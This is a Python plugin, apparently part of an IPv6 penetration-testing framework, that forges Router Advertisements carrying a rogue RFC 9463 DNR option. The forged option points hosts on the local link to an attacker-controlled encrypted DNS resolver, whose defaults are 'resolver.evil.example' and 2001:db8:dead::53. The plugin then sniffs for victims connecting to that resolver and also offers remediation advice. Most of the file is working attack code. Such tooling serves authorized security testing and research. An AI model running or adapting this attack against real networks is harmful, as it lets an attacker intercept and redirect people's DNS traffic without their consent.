"""Rogue RA DNR - encrypted-DNS resolver spoofing via Router Advertisement (survey 2.2.1).

Root cause: Discovery of Network-designated Resolvers (RFC 9463) can be delivered in a
Router Advertisement (Section 6.1, ND option Type 144) as well as in DHCPv6 - so it bites
on the many SLAAC-only networks that run no DHCPv6 at all. ND has no authentication by
default (RFC 3756 / RFC 4861 Sec 11.1), so any on-link node can emit an RA carrying a
forged DNR option: a Service Priority, an Authentication Domain Name (ADN), encrypted
resolver IPv6 address(es) and SvcParams (ALPN, DoH path). A host that adopts the
advertised ADN without validating the resolver certificate against a trusted anchor then
encrypts its DNS straight to the attacker (encrypted-DNS MITM) - the same effect as
``dhcpv6-dnr-spoof`` but one layer down, needing only the ability to send an RA.

Proactive: emit the rogue RA (optionally with a high router preference). The RA DNR
option differs from the DHCPv6 one (RFC 9463 Sec 4.1 vs Sec 6.1): it carries a 32-bit
Lifetime and an explicit SvcParams-Length, and is padded to an 8-octet boundary - all
handled by ``wire.dnr_ra_option``.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr, IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

_PREF = {"low": 3, "medium": 0, "high": 1}


class RogueRADNR(AttackPlugin):
    id = "nd-ra-dnr-spoof"
    name = "Rogue RA DNR (encrypted-DNS resolver spoof via Router Advertisement)"
    category = "nd"
    aliases = ("ra-dnr", "dnr-ra")
    description = (
        "Announce a forged RA (ICMPv6 134) carrying a rogue DNR option (RFC 9463 Sec 6.1, "
        "ND option 144) - an attacker-controlled DoT/DoH resolver (ADN + address + "
        "SvcParams). Hits SLAAC-only networks with no DHCPv6; MITMs the client's encrypted DNS."
    )
    survey_ref = "2.2.1"
    rfc_refs = ("RFC 9463 Sec 6.1", "RFC 9463 Sec 3.3", "RFC 9461", "RFC 9460",
                "RFC 4861 Sec 4.6", "RFC 6105")
    severity = "high"
    dangerous = True
    requires_root = True
    efficacy = (
        "Link-local only: effective where RA-Guard/SEND is absent, the client implements the "
        "RA DNR option (RFC 9463), and adopts the advertised ADN without validating the "
        "resolver certificate against a trusted anchor (RFC 9463 Sec 3.3). RA-Guard defeats it."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("adn", "rogue Authentication Domain Name advertised in the DNR option",
                         default="resolver.evil.example"),
            PluginOption("resolver", "rogue encrypted-DNS resolver IPv6 address(es), comma-separated",
                         default="2001:db8:dead::53"),
            PluginOption("priority", "DNR Service Priority (lower = more preferred)",
                         default=1, type=int),
            PluginOption("dnr-lifetime", "DNR ADN lifetime in seconds (0 = stop using this ADN)",
                         default=3600, type=int),
            PluginOption("alpn", "SvcParams ALPN id(s), comma-separated (dot, h2, h3, doq)",
                         default="dot,h2"),
            PluginOption("dohpath", "SvcParams DoH URI template (RFC 9461); empty to omit",
                         default="/dns-query{?dns}"),
            PluginOption("svc-port", "SvcParams resolver port (omit to use the ALPN default)",
                         default=None, type=int),
            PluginOption("router-lifetime",
                         "RA Router Lifetime in seconds (0 = not a default router, just carry DNR)",
                         default=0, type=int),
            PluginOption("preference", "RA router preference", default="medium",
                         choices=["low", "medium", "high"]),
            PluginOption("dst", "destination IPv6 (default all-nodes ff02::1; or unicast victim)",
                         default=wire.ALL_NODES),
            PluginOption("dst-mac", "explicit L2 MAC for a unicast destination", default=None),
            PluginOption("src", "override source link-local address", default=None),
        ]

    def _dnr_option(self, ctx: AttackContext):
        resolvers = [a.strip() for a in str(ctx.opt("resolver", "")).split(",") if a.strip()]
        alpn = [a.strip() for a in str(ctx.opt("alpn", "")).split(",") if a.strip()]
        dohpath = ctx.opt("dohpath") or None
        port = ctx.opt("svc-port")
        svc = wire.svcb_params(alpn=alpn or None,
                               port=int(port) if port is not None else None,
                               dohpath=dohpath)
        return wire.dnr_ra_option(
            priority=int(ctx.opt("priority", 1)),
            lifetime=int(ctx.opt("dnr-lifetime", 3600)),
            adn=str(ctx.opt("adn", "resolver.evil.example")),
            addrs=resolvers or None,
            svcparams=svc,
        )

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.opt("src") or ctx.src_ip
        dst = ctx.opt("dst") or wire.ALL_NODES
        prf = _PREF.get(ctx.opt("preference", "medium"), 0)

        ra = ICMPv6ND_RA(routerlifetime=int(ctx.opt("router-lifetime", 0)), prf=prf)
        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst, hlim=255)
                / ra / ICMPv6NDOptSrcLLAddr(lladdr=src_mac) / self._dnr_option(ctx)]

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        return ("ip6 and (tcp dst port 853 or udp dst port 853 "
                "or tcp dst port 443 or udp dst port 443)")

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from ipaddress import IPv6Address

        raw_resolvers = [a.strip() for a in str(ctx.opt("resolver", "")).split(",") if a.strip()]
        want = set()
        for a in raw_resolvers:
            try:
                want.add(IPv6Address(a))
            except ValueError:
                continue
        srcs: set[str] = set()
        count = 0
        for pkt in observed:
            try:
                if not pkt.haslayer(IPv6):
                    continue
                try:
                    dst = IPv6Address(pkt[IPv6].dst)
                except ValueError:
                    continue
                if dst in want:
                    count += 1
                    srcs.add(pkt[IPv6].src)
            except Exception:
                continue
        if not count:
            return []
        return [{
            "type": "nd-ra-dnr-encrypted-dns-mitm",
            "title": "Client opened encrypted DNS to the attacker's rogue RA-DNR resolver",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 9463 Sec 6.1",
            "detail": (
                f"{len(srcs)} client(s) ({', '.join(sorted(srcs))}) connected to the "
                "attacker-advertised encrypted resolver after accepting the rogue RA DNR "
                "option - the attacker now MITMs the client's (encrypted) DNS on a network "
                "that need not run DHCPv6 at all."
            ),
            "evidence": f"{count} connection packet(s) to {', '.join(raw_resolvers)}",
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Deploy RA-Guard (RFC 6105 / BCP 199) to drop rogue Router Advertisements on "
            "access ports, and SEND (RFC 3971) where feasible. Do not adopt an RA-provided "
            "DNR ADN as a trust anchor: validate the resolver's certificate against the ADN "
            "(PKIX, RFC 9463 Sec 3.3 / Sec 7.1) before use, so a forged RA DNR cannot "
            "silently redirect encrypted DNS."
        )
